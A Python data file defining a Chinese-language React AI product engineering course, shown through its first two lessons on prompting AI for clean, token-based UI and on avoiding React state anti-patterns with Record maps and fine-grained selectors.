"""Visual-first frontend curriculum path: React AI Product Engineering (Track 2).

Focuses on practical product workflows for building React AI applications:
commanding AI to produce clean UI without generic AI slop, reviewing React
state patterns, crafting smooth streaming & abort UX, securing rich Markdown/SVG
output, building Generative UI cards, Copilot Human-in-the-Loop workflows, and
running automated Playwright / Playwright MCP acceptance checks.
"""

from __future__ import annotations

from textwrap import dedent
from typing import Any

__all__ = ["PATH_REACT_AI_APP"]


def _block(text: str) -> str:
    """Normalize indentation and outer whitespace for multi-line markdown and code snippets."""
    return dedent(text).strip()


PATH_REACT_AI_APP: dict[str, Any] = {
    "id": "react-ai-app",
    "title": "React AI 产品开发",
    "subtitle": "学会指挥 AI 做出高级感界面，掌握流式体验、交互卡片、副驾驶审批与上线验收",
    "track": "frontend",
    "level": "前端 / 全栈实战",
    "estimated_hours": 7,
    "tags": [
        "React",
        "Vercel AI SDK",
        "Streamdown",
        "Generative UI",
        "CopilotKit",
        "Playwright",
    ],
    "accent_color": "#0f766e",
    "summary": (
        "不背枯燥的底层协议和框架八股，聚焦前端同学如何指挥 AI 做出真正可上线的 React AI 产品。"
        "从驯化 AI 告别廉价紫渐变、借大厂状态心智快速审查代码，到打磨流式体验、安全富媒体渲染、"
        "交互式卡片、副驾驶人工审批和真浏览器自动化验收，一步步走完现代 AI 前端交付全链路。"
    ),
    "nodes": [
        {
            "id": "fe-01-ai-ui-workflow",
            "title": "告别“AI 味”界面",
            "subtitle": "别再对 AI 喊“做得炫酷高大上”！先给色卡和标准零件，再照着参考图搭界面",
            "stage": "L1 · 审美工程与状态心智",
            "stage_order": 1,
            "difficulty": "beginner",
            "estimated_minutes": 35,
            "tags": ["shadcn/ui", "v0", "Tailwind CSS", "Design Tokens", "UI Prompting"],
            "prerequisites": [],
            "summary": (
                "为什么每次让 AI 做网页，最后都变成紫蓝渐变背景、发光按钮加三张大圆角卡片？"
                "这节课用“带装修队”的道理告诉你：问题不在 AI 审美差，而在你没给色卡和家具清单，让它自由发挥了。"
            ),
            "visual_guide": {
                "analogy": {
                    "headline": "指挥 AI 做界面像找装修队：先递上油漆色卡和标准家具单，再分房间施工",
                    "metaphor": (
                        "你对着装修队长只喊一句“给我装出高级科技感”，工人一定会把最俗的网红粉紫灯带、发光球全堆进客厅；"
                        "但如果你先拿出一张白灰蓝标准色卡、指明只能买某几个型号的实木家具，再贴一张理想样板间照片让工人按玄关和书房分块施工，装出来就一定是克制耐看的精品。"
                    ),
                    "pain_point": (
                        "每次对 AI 说“做个现代高级的工作台”，它十次里有九次吐出浓重的紫蓝渐变、炫光阴影和满屏小火箭 Emoji；"
                        "而且只要多改两轮，字体大小和间距就开始乱飘。"
                    ),
                },
                "illustration": {
                    "src": "/learn/illustrations/fe-01-ai-ui-workflow.webp",
                    "alt": "左右对比插画：左侧是杂乱紫粉灯管与歪斜积木的失控装修，右侧是挂着蓝灰白色卡板与双栏草图的极简工作室",
                    "caption": "点击图上标注或下方剧场分幕，对比“没立规矩翻车”与“三步驯化出高级界面”的完整过程。",
                    "pins": [
                        {
                            "id": "pin-slop",
                            "label": "❌ 紫粉霓虹 AI 味",
                            "sublabel": "只喊“炫酷高级”的后果",
                            "x": 24,
                            "y": 46,
                            "labelY": 13,
                            "tone": "red",
                            "frameIndex": 0,
                        },
                        {
                            "id": "pin-tokens",
                            "label": "① 挂好标准色卡",
                            "sublabel": "锁死白/灰/蓝语义代号",
                            "x": 64,
                            "y": 24,
                            "labelY": 39,
                            "tone": "blue",
                            "frameIndex": 1,
                        },
                        {
                            "id": "pin-blocks",
                            "label": "② 只拼标准积木",
                            "sublabel": "复用 shadcn，禁用乱飞 Emoji",
                            "x": 64,
                            "y": 66,
                            "labelY": 83,
                            "tone": "teal",
                            "frameIndex": 2,
                        },
                        {
                            "id": "pin-layout",
                            "label": "③ 照双栏草图搭",
                            "sublabel": "先搭骨架点头再填卡",
                            "x": 87,
                            "y": 49,
                            "labelY": 14,
                            "tone": "green",
                            "frameIndex": 3,
                        },
                    ],
                    "story_frames": [
                        {
                            "id": "fe-act-1",
                            "act_label": "第 1 / 5 幕 · 为什么总是满屏紫蓝灯管？",
                            "short_tab": "① 为什么有AI味",
                            "narration": "当你对 AI 喊“给我画个炫酷现代的网站”，却不给任何边界，它就会套用网上最泛滥的比赛模板：左半边这种刺眼紫粉霓虹灯管、歪斜彩球和三张发光卡片立刻堆满屏幕。",
                            "active_pin_ids": ["pin-slop"],
                            "camera": {"scale": 1.18, "originX": 24, "originY": 50},
                            "spotlight": {"x": 24, "y": 52, "rx": 21, "ry": 34},
                            "alert_box": {
                                "x": 25,
                                "y": 54,
                                "w": 34,
                                "h": 54,
                                "label": "❌ 没给规矩 = 自由放飞翻车",
                                "tone": "bad",
                            },
                            "bubble": {
                                "x": 74,
                                "y": 54,
                                "speaker": "没收约束的 AI",
                                "statusTag": "网红模板警告",
                                "tone": "bad",
                                "text": "主人说要炫酷科技感！那我就把紫蓝渐变、发光球和 🚀✨ 全堆上去！",
                            },
                        },
                        {
                            "id": "fe-act-2",
                            "act_label": "第 2 / 5 幕 · 第一步：先往墙上挂色卡",
                            "short_tab": "② 先挂标准色卡",
                            "narration": "想洗掉塑料感，第一件事是断掉 AI 乱选颜色的权力：先把墙上这几张白、浅灰、苹果蓝语义色卡挂好，规定代码里只准写“卡片底色、主按钮色”等代号，严禁乱写紫蓝渐变。",
                            "active_pin_ids": ["pin-tokens"],
                            "camera": {"scale": 1.12, "originX": 65, "originY": 32},
                            "spotlight": {"x": 65, "y": 20, "rx": 18, "ry": 20},
                            "alert_box": {
                                "x": 64,
                                "y": 19,
                                "w": 24,
                                "h": 27,
                                "label": "✅ 语义颜色代号锁定",
                                "tone": "good",
                            },
                            "bubble": {
                                "x": 22,
                                "y": 56,
                                "speaker": "装修队长（你）",
                                "statusTag": "立规矩 1/3",
                                "tone": "info",
                                "text": "霓虹灯全撤掉！全屋只准用墙上这 4 张白灰蓝标准色卡，不许私自调色！",
                            },
                        },
                        {
                            "id": "fe-act-3",
                            "act_label": "第 3 / 5 幕 · 第二步：限定标准零件积木",
                            "short_tab": "③ 锁定标准积木",
                            "narration": "定了颜色还不够，还要把桌上的几何木积木（本地 shadcn/ui 标准按钮、卡片和线性图标）发给 AI：只能拿这几款尺寸统一的现成积木拼装，不准乱造大圆角和花哨表情。",
                            "active_pin_ids": ["pin-blocks"],
                            "camera": {"scale": 1.18, "originX": 65, "originY": 64},
                            "spotlight": {"x": 64, "y": 62, "rx": 14, "ry": 18},
                            "beams": [
                                {
                                    "fromX": 65,
                                    "fromY": 31,
                                    "toX": 64,
                                    "toY": 55,
                                    "color": "#0f766e",
                                    "label": "按色卡配组件",
                                }
                            ],
                            "bubble": {
                                "x": 22,
                                "y": 56,
                                "speaker": "标准零件库",
                                "statusTag": "立规矩 2/3",
                                "tone": "good",
                                "text": "按钮、边框、图标全部用标准尺寸积木拼接，风格 100% 统一不漂移！",
                            },
                        },
                        {
                            "id": "fe-act-4",
                            "act_label": "第 4 / 5 幕 · 第三步：贴张参考草图分块搭",
                            "short_tab": "④ 对着草图搭",
                            "narration": "最后把右侧这张“左导航 + 右工作区”的干净双栏线框草图摆到桌前：先让 AI 照着搭出大骨架，你看了觉得留白舒服、比例对劲，再一块块往里面添卡片和按钮。",
                            "active_pin_ids": ["pin-layout"],
                            "camera": {"scale": 1.18, "originX": 86, "originY": 52},
                            "spotlight": {"x": 88, "y": 52, "rx": 14, "ry": 21},
                            "beams": [
                                {
                                    "fromX": 69,
                                    "fromY": 62,
                                    "toX": 82,
                                    "toY": 56,
                                    "color": "#16a34a",
                                    "label": "拼进双栏骨架",
                                }
                            ],
                            "alert_box": {
                                "x": 88,
                                "y": 52,
                                "w": 20,
                                "h": 34,
                                "label": "✅ 先骨架后细节",
                                "tone": "good",
                            },
                            "bubble": {
                                "x": 22,
                                "y": 56,
                                "speaker": "视觉验收",
                                "statusTag": "立规矩 3/3",
                                "tone": "good",
                                "text": "给一张参考图胜过写 500 字形容词！先搭框架再填肉，一次就出高级感！",
                            },
                        },
                        {
                            "id": "fe-act-5",
                            "act_label": "第 5 / 5 幕 · 全景对比：三步洗掉 AI 塑料味",
                            "short_tab": "⑤ 全景对比通关",
                            "narration": "合上对比图回头看：右边工作室之所以看着像苹果或 Notion 出品的软件，靠的不是玄学审美，而是“先挂色卡 → 再锁积木 → 照参考图分块施工”的三板斧。",
                            "active_pin_ids": ["pin-slop", "pin-tokens", "pin-blocks", "pin-layout"],
                            "camera": {"scale": 1.0, "originX": 50, "originY": 50},
                            "beams": [
                                {
                                    "fromX": 65,
                                    "fromY": 31,
                                    "toX": 64,
                                    "toY": 55,
                                    "color": "#0071e3",
                                },
                                {
                                    "fromX": 69,
                                    "fromY": 62,
                                    "toX": 82,
                                    "toY": 56,
                                    "color": "#16a34a",
                                    "label": "高级质感达成",
                                },
                            ],
                            "bubble": {
                                "x": 22,
                                "y": 62,
                                "speaker": "一句话总结",
                                "statusTag": "去AI味通关",
                                "tone": "good",
                                "text": "少写空洞形容词，多定死色卡、标准零件和参考草图，AI 立马变专业前端！",
                            },
                        },
                    ],
                },
                "glossary": [
                    {
                        "term": "语义颜色变量（Design Tokens）",
                        "plain": "不写死“#7c3aed 这种具体色号”，而是起“主背景色、卡片底色、边框线色”这样的统一代号。",
                        "analogy": "就像房间里写“主墙刷 1 号漆”，以后想换风格只要换掉 1 号桶里的漆，全屋颜色自动跟着变。",
                    },
                    {
                        "term": "shadcn/ui 本地零件库",
                        "plain": "一套提前准备好、代码就放在你项目文件夹里的标准按钮、弹窗和输入框零件。",
                        "analogy": "就像去宜家买现成的标准板材拼衣柜，不用每次都让木匠现砍木头重造一把椅子。",
                    },
                    {
                        "term": "“AI 塑料味”（AI Slop）",
                        "plain": "大模型偷懒时最爱套用的廉价网红模板：紫蓝渐变、发光圆角按钮、居中大标题配三卡片、乱飞 Emoji。",
                        "analogy": "就像所有旅游纪念品店都在卖一模一样的发光钥匙扣，一眼看过去就知道是批量流水线货。",
                    },
                    {
                        "term": "点选元素微调（Design Mode）",
                        "plain": "直接在浏览器里用鼠标点中那个歪掉的按钮，把它的真实位置和样式截图一起喂给 AI 改。",
                        "analogy": "与其打电话干喊“门左边第三个抽屉往右挪一点”，不如直接伸手指着它拍张照发过去。",
                    },
                ],
                "interactive_demo": {
                    "kind": "ui-unslop-sim",
                    "title": "动手点一点：看小网页怎么 3 秒洗掉“AI 塑料味”",
                    "subtitle": "依次打开下面 3 个约束开关，亲眼看一个满屏紫渐变发光模板如何变成克制高级的工作台",
                },
                "diagram": {
                    "title": "一图看懂：四步把 AI 驯化成审美在线的前端搭档",
                    "caption": "核心秘诀不是多背几句夸赞词，而是“先划定色卡和零件范围，再给参考图分步搭”。",
                    "mermaid": _block(r"""
                        flowchart TD
                            A["① 先定死颜色代号（主底色 / 卡片底 / 边框线）"] --> B["② 限定只能用本地标准组件和线性小图标"]
                            B --> C["③ 贴一张你喜欢的清爽网页截图当参考"]
                            C --> D["④ 先搭左导航右画布骨架，再往里填内容"]
                            D --> E["⑤ 局部微调时直接指着浏览器元素截图让它改"]
                    """),
                },
                "real_cases": [
                    {
                        "title": "让 AI 帮忙做一个“知识库工作台”网页",
                        "scene": "前端新手小陈想在 1 小时内搭出一个清爽的文档管理页面给老板演示。",
                        "before": "直接对 AI 说：“帮我用 React 写一个超炫酷、现代感十足的知识库产品首页”，结果出来深紫色星空渐变背景、霓虹发光按钮加三个飘在半空的透明卡片，老板看完皱眉说像外包模板。",
                        "after": "截了一张 Notion 风格清爽白底界面，附上一句约束：“只准用浅灰白背景、#0071e3 蓝色主按钮、极细灰边框和标准图标，禁止任何渐变和 Emoji，先写双栏骨架”。",
                        "result": "第一版输出就像上线多年的成熟软件，老板当场通过进入下一步业务对接。",
                    },
                    {
                        "title": "调整页面右上角“导出按钮”周围挤在一起的问题",
                        "scene": "页面大致已经有了，只觉得右上角几个按钮太挤、卡片间距有点乱。",
                        "before": "在对话框用纯文字反复指挥：“把顶部右边的第二个按钮向左移一点，底下卡片留白放大点”，AI 找错了组件，连带着把左边栏导航也改歪了。",
                        "after": "用 Orca Design Mode 或浏览器开发者工具直接点中那个顶栏区域，把精确的元素代码和局部截图一键发给 AI，只让它调这 10 行间距。",
                        "result": "1 次精准修好，周围本来正常的区域纹丝不动。",
                    },
                ],
                "pitfall_compare": [
                    {
                        "bad": "在 Prompt 里堆砌“极致高级、炫酷科技感、大师级审美”等虚无缥缈的形容词",
                        "good": "明确写清：“白灰浅色底，仅允许 1 个品牌主色，禁用紫蓝渐变、发光阴影和装饰 Emoji”",
                        "why": "大模型读过太多黑客松参赛 Demo，“炫酷科技感”恰恰会触发最廉价的紫渐变模板；具体颜色与禁令才能真正锁住质感。",
                    },
                    {
                        "bad": "一条消息让 AI 一次性吐出整套页面：侧边栏、表格、弹窗和设置中心全混一起",
                        "good": "分两步走：第 1 轮先搭出左侧导航 + 右侧空画布框架，确认留白舒服了再逐块填卡片",
                        "why": "一次生成上千行代码时，模型写到后面就忘了前面的尺寸规矩；小步快跑分块搭几乎零返工。",
                    },
                ],
                "when_to_use": {
                    "use_when": [
                        "启动任何新网页、管理后台或 AI 产品工作台，想第一版就看起来克制耐看",
                        "发现 AI 已经开始往代码里塞刺眼的渐变、大圆角炫光框或乱七八糟的小图标",
                        "团队多人协作改页面，需要保证 10 个页面看起来像同一套产品",
                    ],
                    "avoid_when": [
                        "自己本机跑 5 分钟就删掉的临时测试页，不用在美观上花时间",
                        "公司老系统明确规定死守旧版样式库、不允许改公共样式文件",
                    ],
                },
                "case_studies": [
                    {
                        "name": "shadcn/ui（把零件代码放自己家里的组件库）",
                        "repo_or_url": "https://github.com/shadcn-ui/ui",
                        "problem": "传统组件库把代码封死在第三方包里，AI 想微调一点风格就只能往外面乱套覆盖类名，越改越花。",
                        "solution": "把常用按钮、弹窗直接放进你的本地项目文件夹，并把所有颜色抽成 `--background`、`--card` 等语义名字。AI 只负责拼装，不能乱发明新颜色。",
                        "takeaway": "让 AI 拿现成标准零件搭乐高，而不是每次让它徒手捏泥人。",
                    },
                    {
                        "name": "Vercel v0 & Orca Design Mode",
                        "repo_or_url": "https://github.com/stablyai/orca",
                        "problem": "靠纯文字给 AI 描述“页面长什么样、哪里歪了”，就像盲人摸象，来回描述十句不如看一眼图。",
                        "solution": "Vercel v0 允许先上传参考截图快速拉出干净初稿；本地细节调整时，类似 Orca Design Mode 可直接在浏览器里点中元素，把截图和样式代码一键打包发给 AI。",
                        "takeaway": "能贴参考图就别干写长作文，能直接点选元素截图就别凭空形容位置。",
                    },
                ],
                "ai_playbook": {
                    "steps": [
                        "先在项目样式文件里确定好 4 个基本代号：页面底色、卡片底色、边框线色、主按钮色。",
                        "顺手找一张你觉得耐看的成熟产品截图（比如 Notion、Linear 或苹果官网风格），作为本次的“参考样板”。",
                        "复制下面这段立好规矩的指令发给 AI，先让它搭骨架，你点头后再让它往里填内容。",
                    ],
                    "prompt_title": "一键复制：指挥 AI 做出干净高级、绝不花哨界面的标准指令",
                    "prompt_template": _block(r"""
                        请参考我附上的目标界面风格图，帮我构建【模块名：例如 AI 文档工作台】。
                        为了保证界面耐看专业，请严格遵守下面这几条硬规矩：
                        1. 只使用项目里现有的语义颜色变量（如 bg-background、bg-card、border-border、bg-primary），严禁自己写紫蓝渐变、发光霓虹阴影或十六进制色值；
                        2. 所有按钮、列表、图标一律复用项目里的标准组件和线性图标，禁止乱加装饰性 Emoji（如 🚀✨🔥）；
                        3. 留足呼吸感与留白，信息层级分明。本轮请先只搭出【左侧导航 + 右侧主画布骨架】，等我确认布局舒服后，再继续往里面填详细内容。
                    """),
                },
            },
            "content_markdown": _block(r"""
                很多人第一次用 AI 写网页时都会疑惑：**为什么我明明让它“做个好看点的页面”，最后出来的却总是千篇一律的紫蓝渐变、半透明大发光框，外加三张大卡片？**

                其实原因特别简单：**模型读过全网几十万个黑客松临时 Demo。只要你说“现代炫酷 AI 产品”，它脑子里最先蹦出来的默认模板就是这套“夜店霓虹风”。**

                ### 1. 想让界面立刻变高级，别再夸形容词，要学会“立规矩”

                让 AI 做出像专业团队出品的界面，秘诀不在把 Prompt 写得多华丽，而在于**帮它把不能乱画的边界全部卡死**：

                1. **先发一张“标准色卡”**：不准模型随手写具体颜色，规定它只能用你提前起好名字的代号（比如：页面底色用浅灰白、卡片用纯白、细边框用浅灰、重点操作按钮才用苹果蓝）。
                2. **给它一套“标准化积木”**：明确告诉 AI 按钮、弹窗和输入框必须直接用项目里现有的组件库（比如 `shadcn/ui`），图标统一用细线条矢量图标，**明令禁止乱塞 🚀✨ 这种装饰表情符号**。
                3. **先搭房梁，再摆家具**：千万别在一句话里让 AI 从导航栏写到设置弹窗。先贴一张你喜欢的干净产品截图，让它**只搭出左侧导航加右侧主画布的双栏空架子**；你看着比例舒服了，再一块一块往里面填内容。

                ### 2. 上面交互小实验里藏着的 3 个真实道理

                你在上方实验台点开那 3 个开关时，应该已经亲眼看到：**哪怕后台一行字没改，只要依次锁死“色卡 + 零件 + 双栏参考骨架”，画面马上就从“廉价网红页”变成了“能直接卖给客户的软件”**。以后每次审视 AI 交上来的页面，只要看见刺眼渐变、发光按钮或乱飞 Emoji，立刻打回让它照这 3 条规矩改掉就行。
            """),
            "code_examples": [
                {
                    "title": "对照看看：遵守“色卡+零件规矩”写出来的干净工作台代码",
                    "language": "typescript",
                    "code": _block(r"""
                        // src/components/WorkspaceShell.tsx
                        import { Plus, MessageSquare } from "lucide-react";
                        import { Button } from "@/components/ui/button";

                        export function WorkspaceShell({ children }: { children: React.ReactNode }) {
                          return (
                            <div className="flex h-screen bg-background text-foreground">
                              <aside className="flex w-64 flex-col border-r border-border bg-card p-3">
                                <Button variant="outline" className="mb-3 justify-start gap-2">
                                  <Plus className="h-4 w-4" />
                                  新建对话
                                </Button>
                                <div className="flex items-center gap-2 rounded-md px-2.5 py-2 text-sm text-muted-foreground hover:bg-muted">
                                  <MessageSquare className="h-4 w-4 shrink-0" />
                                  <span className="truncate">产品方案草稿</span>
                                </div>
                              </aside>
                              <main className="min-w-0 flex-1 overflow-hidden">{children}</main>
                            </div>
                          );
                        }
                    """),
                    "explanation": "注意看：这段代码里没有出现任何具体色号，只用了 bg-background、bg-card、border-border 这些“语义代号”，以后哪怕整套系统切换深色模式，也完全不用改这一页的代码。",
                }
            ],
            "hands_on_task": {
                "title": "用 3 条规矩，让 AI 给你搭一个清爽不土的工作台外壳",
                "goal": "学会用“语义色卡 + 标准零件库 + 分块先搭骨架”的组合拳，亲手做出第一版绝无 AI 塑料味的页面外壳。",
                "deliverable": "一个包含浅色语义变量配置和清晰双栏结构（左导航 + 右主区）的干净 React 组件。",
                "checklist": [
                    "检查页面代码里没有任何紫蓝渐变、刺眼发光阴影或装饰性 Emoji",
                    "颜色全部引用了语义变量名，而不是直接写死 #xxxxxx 十六进制色号",
                    "遵循“先搭骨架、确认后再往里加详细模块”的两步走节奏",
                ],
            },
            "resources": [
                {
                    "title": "shadcn/ui 官方主题与语义变量文档",
                    "url": "https://ui.shadcn.com/docs/theming",
                    "type": "docs",
                    "note": "查看标准语义 CSS 变量命名规范（background、card、muted、primary 等）。",
                },
                {
                    "title": "shadcn/ui GitHub 仓库",
                    "url": "https://github.com/shadcn-ui/ui",
                    "type": "repo",
                    "note": "学习如何通过本地源码级组件库让 AI 生成高度可控的 UI。",
                },
                {
                    "title": "Vercel v0 官方工作台",
                    "url": "https://v0.app",
                    "type": "guide",
                    "note": "体验上传参考截图 + shadcn 原语分块迭代 React 界面的标准工作流。",
                },
                {
                    "title": "Orca Design Mode（浏览器点选元素直传 Agent 上下文）",
                    "url": "https://orca.dev/docs/browser/design-mode",
                    "type": "docs",
                    "note": "直接在内置浏览器点击页面 UI，一键附带 HTML/CSS 与截图给前端 Agent 精修。",
                },
            ],
            "builtin_quiz": [
                {
                    "question": "为了让 AI 不再吐出“紫蓝渐变 + 发光按钮 + 三张大卡片”的廉价模板风，最管用的做法是？",
                    "options": [
                        "在指令末尾反复强调“一定要高大上、大师级审美”",
                        "先定死语义颜色变量和本地标准组件清单，再贴参考图分块搭骨架",
                        "换用十种不同的样式库让 AI 自己挑选",
                        "先让 AI 随便生成，完了再手工一行行覆盖颜色",
                    ],
                    "correct_index": 1,
                    "explanation": "收紧模型的自由发挥空间（定死色卡、标准积木和参考骨架），比空喊形容词管用得多。",
                },
                {
                    "question": "当你脑子里对新工作台页面已经有清晰样子时，给 AI 提供什么输入改得最准、最快？",
                    "options": [
                        "贴上一张你喜欢的清爽产品截图或草图，限定好颜色和零件规矩后先搭双栏骨架",
                        "不贴任何图，光写 5000 字产品说明书一次性让它生成整套系统",
                        "不给任何约束，让 AI 先随机画五个完全不同风格的版本碰运气",
                        "要求 AI 自己用代码画一堆炫酷插画代替标准卡片",
                    ],
                    "correct_index": 0,
                    "explanation": "一张截图能直接传递留白比例和信息密度，再配合先搭骨架后填内容，几乎零返工。",
                },
                {
                    "question": "检查 AI 刚写完的界面代码时，看到下面哪一处就能判断它又开始犯“AI 塑料味 / 样式失控”的毛病了？",
                    "options": [
                        "按钮乖乖复用了项目里的标准 @/components/ui/button",
                        "卡片边框用了统一的语义代号 border-border",
                        "突然自己写了刺眼的紫蓝渐变背景色号（如 from-[#8b5cf6] to-[#3b82f6]）还塞了一堆 🚀✨ Emoji",
                        "左侧导航固定了宽度，右侧内容区设置了不溢出保护",
                    ],
                    "correct_index": 2,
                    "explanation": "绕开全局色卡代号硬写紫蓝渐变和花哨 Emoji，就是典型的“AI 塑料味”回潮信号。",
                },
            ],
        },
        {
            "id": "fe-02-react-state-mindset",
            "title": "React 状态心智与审查",
            "subtitle": "别背 React API！学“快递柜格号”放东西法，三秒抓出 AI 写的卡顿和死循环炸弹",
            "stage": "L1 · 审美工程与状态心智",
            "stage_order": 1,
            "difficulty": "beginner",
            "estimated_minutes": 50,
            "tags": ["React", "Zustand", "LobeChat", "Code Review", "State Management"],
            "prerequisites": ["fe-01-ai-ui-workflow"],
            "summary": (
                "AI 写页面最爱犯两个坏毛病：用 useEffect 当二传手搬运状态导致页面乱闪或死循环，"
                "以及让每条历史气泡都订阅整份数据列表导致打字机一跑就卡成幻灯片。"
                "这节课用“按快递柜格号取件”的比喻，教你三秒内审出 AI 代码里的性能炸弹。"
            ),
            "visual_guide": {
                "analogy": {
                    "headline": "别每次收快递都拉响全楼大喇叭，按快递柜格号点对点只亮那一格的灯",
                    "metaphor": (
                        "AI 常写的“整库订阅 + 数组挨个查找”，就像楼下刚到一件快递就拿大喇叭喊全楼住户一起下楼翻箱子——"
                        "第 30 条回复每吐一个新字，前面 29 条历史气泡全都跟着重画一遍；"
                        "而 LobeChat 的“Record 字典 + 细粒度 Selector”就像智能快递柜，每个气泡只盯着自己的格号，"
                        "哪一格有新字就只亮那一格的灯，其他住户安安静静睡大觉。"
                    ),
                    "pain_point": (
                        "对话稍微聊长一点，打字机就开始明显掉帧卡顿，甚至输入框敲字都发滞；"
                        "有时候切换页面还会先闪现上一条数据再跳成新值，或者莫名其妙死循环把浏览器标签页卡死。"
                    ),
                },
                "glossary": [
                    {
                        "term": "Record 字典（按编号存详情）",
                        "plain": "把每条会话或消息按唯一编号放进花括号字典里，查哪一条直接凭编号秒拿，不用从头翻数组。",
                        "analogy": "就像快递柜每个格门贴好固定编号，取件直接输入格号“108”弹开门，不用把 100 个箱子全翻一遍。",
                    },
                    {
                        "term": "细粒度 Selector（点对点取件员）",
                        "plain": "让每个前端小组件只订阅自己要展示的那一个具体字段（比如单条消息内容），绝不把整棵状态树全抱过来。",
                        "analogy": "只看自家邮箱有没有新信，隔壁邻居家每天收几十个包裹都跟你毫无关系。",
                    },
                    {
                        "term": "useEffect 状态搬运工（经典反模式）",
                        "plain": "明明能当场算出来的字，非要多建一个状态变量，再用 useEffect 监听变化去手动抄一遍。",
                        "analogy": "就像把客厅温度计的读数专门派个人抄到卧室小黑板上，不仅慢半拍，抄来抄去还容易打架死循环。",
                    },
                    {
                        "term": "派生状态（当场口算）",
                        "plain": "依赖现有数据直接计算出来的结果（比如“姓 + 名”拼全名），在组件渲染时直接一行算出，不另存一份。",
                        "analogy": "菜价和斤数都写明了，结账时直接心算乘积，不需要专门再找张纸记下来。",
                    },
                ],
                "interactive_demo": {
                    "kind": "pipeline-sandbox-sim",
                    "title": "动手点一点：看状态怎么管才不会让聊天页卡死乱闪",
                    "subtitle": "切换两种做法，看界面是一路卡死崩溃还是丝滑通过",
                    "scenarios": [
                        {
                            "id": "sc-1",
                            "label": "流式输出第 30 条消息",
                            "input_prompt": "AI 正以每秒 30 次分片的速度，往第 30 条回复气泡里流式吐字",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "气泡组件直接全量解构 useChatStore() 拿整条消息数组", "state": "ok"},
                                    {"label": "第2步", "detail": "每次追加 1 个字符，30 个气泡全部收到“数组变了”的广播", "state": "warn"},
                                    {"label": "第3步翻车", "detail": "29 条历史气泡每秒陪跑重画 30 次，页面掉帧发烫、打字发卡", "state": "fail"},
                                ],
                                "outcome": "聊不到五分钟电脑风扇狂转，用户在输入框敲字都要等半拍才显示。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "顺序放 activeIds 数组，正文按编号存进 messagesMap Record 字典", "state": "ok"},
                                    {"label": "第2步", "detail": "每个气泡只写细粒度 Selector 订阅自己的 messagesMap[id]?.content", "state": "ok"},
                                    {"label": "第3步", "detail": "追加字符时只亮最后 1 个格号的灯，前 29 条历史气泡 0 次重画", "state": "ok"},
                                ],
                                "outcome": "哪怕聊到上百轮带着长代码块，流式吐字依然 60 帧丝滑顺畅。",
                            },
                        },
                        {
                            "id": "sc-2",
                            "label": "用姓和名实时显示全名",
                            "input_prompt": "用户在个人资料框里把“张”改成了“李”，界面要同步更新欢迎语",
                            "bad": {
                                "title": "踩坑裸奔做法",
                                "badge": "页面翻车",
                                "steps": [
                                    {"label": "第1步", "detail": "AI 多建了一个 localFullName 状态变量专门存全名", "state": "ok"},
                                    {"label": "第2步", "detail": "又写 useEffect 监听 firstName 变化后再去 setLocalFullName", "state": "warn"},
                                    {"label": "第3步翻车", "detail": "每次按键先闪一帧旧名字再跳成新名字，互相依赖时直接卡死浏览器", "state": "fail"},
                                ],
                                "outcome": "界面一闪一闪像坏掉的霓虹灯，严重时直接弹出最大更新深度报错。",
                            },
                            "good": {
                                "title": "稳妥前端护栏",
                                "badge": "丝滑体验",
                                "steps": [
                                    {"label": "第1步", "detail": "删光多余的 localFullName 状态和搬运工 useEffect", "state": "ok"},
                                    {"label": "第2步", "detail": "直接在渲染函数里写一行 const fullName = firstName + lastName", "state": "ok"},
                                    {"label": "第3步", "detail": "组件按最新数据一次算出并直接上屏，没有任何多余重画", "state": "ok"},
                                ],
                                "outcome": "代码少了一半，文字随改随变零闪烁，彻底告别状态打架和死循环。",
                            },
                        },
                    ],
                },
                "diagram": {
                    "title": "一图看懂：不卡顿、可秒级定位的 AI 对话快递柜结构",
                    "caption": "轻量 ID 数组专管排队顺序，Record 字典按编号存详情，每个气泡通过细粒度 Selector 只看自己的那一格。",
                    "mermaid": _block(r"""
                        flowchart TD
                            A["① sessionIds 轻量排序数组"] --> B["② 侧边栏只按顺序展示标题"]
                            C["③ messagesMap Record 快递柜字典"] --> D["④ 按消息编号秒取对应那一格"]
                            D --> E["⑤ 细粒度 Selector 点对点订阅"]
                            E --> F["⑥ 流式吐字只刷新最后一条气泡，历史气泡零重绘"]
                    """),
                },
                "real_cases": [
                    {
                        "title": "AI 客服工作台越聊越卡，输入框敲字延迟半秒",
                        "scene": "实习生用 AI 搭了一版客服对话界面，刚测前 3 句话还很流畅，正式导入 40 条测试记录后整页卡顿。",
                        "before": "AI 图省事在每个消息组件顶部写了 `const { messages } = useChatStore()`，还在列表里用 `.find()` 查找回复。大模型每秒吐 30 个词时，40 条历史气泡每次全跟着重画一遍。",
                        "after": "按照“ID 列表 + Record 字典”拆开存储，把每个气泡的订阅缩窄到 `(s) => s.messagesMap[id]?.content` 单个字符串。",
                        "result": "打开 React Profiler 一测，流式吐字期间历史气泡重绘次数从每次 40 次降为 0 次，输入框跟手度立竿见影。",
                    },
                    {
                        "title": "切换客户档案标签页，标题总先闪成上一个人的名字",
                        "scene": "点击左侧不同客户卡片切到右侧详情页时，顶部客户抬头总会极短暂地闪一下前一位客户的旧姓名。",
                        "before": "AI 写了 `useState` 存标题，又配了个 `useEffect` 在 `props.customer` 变化时去 `setTitle`。渲染先用旧 state 画一遍，等 Effect 跑完才重画成新名字。",
                        "after": "果断删掉冗余的 `useState` 和 `useEffect`，直接在渲染体里通过当前 `customer` 计算出展示标题。",
                        "result": "切换客户毫秒级直出正确名称，再也没有烦人的闪屏重影，还删掉了 20 行容易出 Bug 的代码。",
                    },
                ],
                "case_studies": [
                    {
                        "name": "LobeChat（开源 AI 对话架构标杆）",
                        "repo_or_url": "https://github.com/lobehub/lobe-chat",
                        "problem": "几十个会话快速切换、长对话高速流式打字时，如果把所有详情塞在数组里整块订阅，页面一跑就卡。",
                        "solution": "约定“顺序数组”和“Record<string, Detail> 实体字典”彻底分开存，读取统一收口成纯 Selector 函数按 ID 精准拿取。",
                        "takeaway": "存先后顺序用轻量数组，存实体内容和缓存永远用 Record 字典。",
                    },
                    {
                        "name": "Zustand（轻量级状态管理库）",
                        "repo_or_url": "https://github.com/pmndrs/zustand",
                        "problem": "AI 经常图省事写无参数全量订阅 `const store = useChatStore()`，任何无关小字段更新都会把组件拽着重画。",
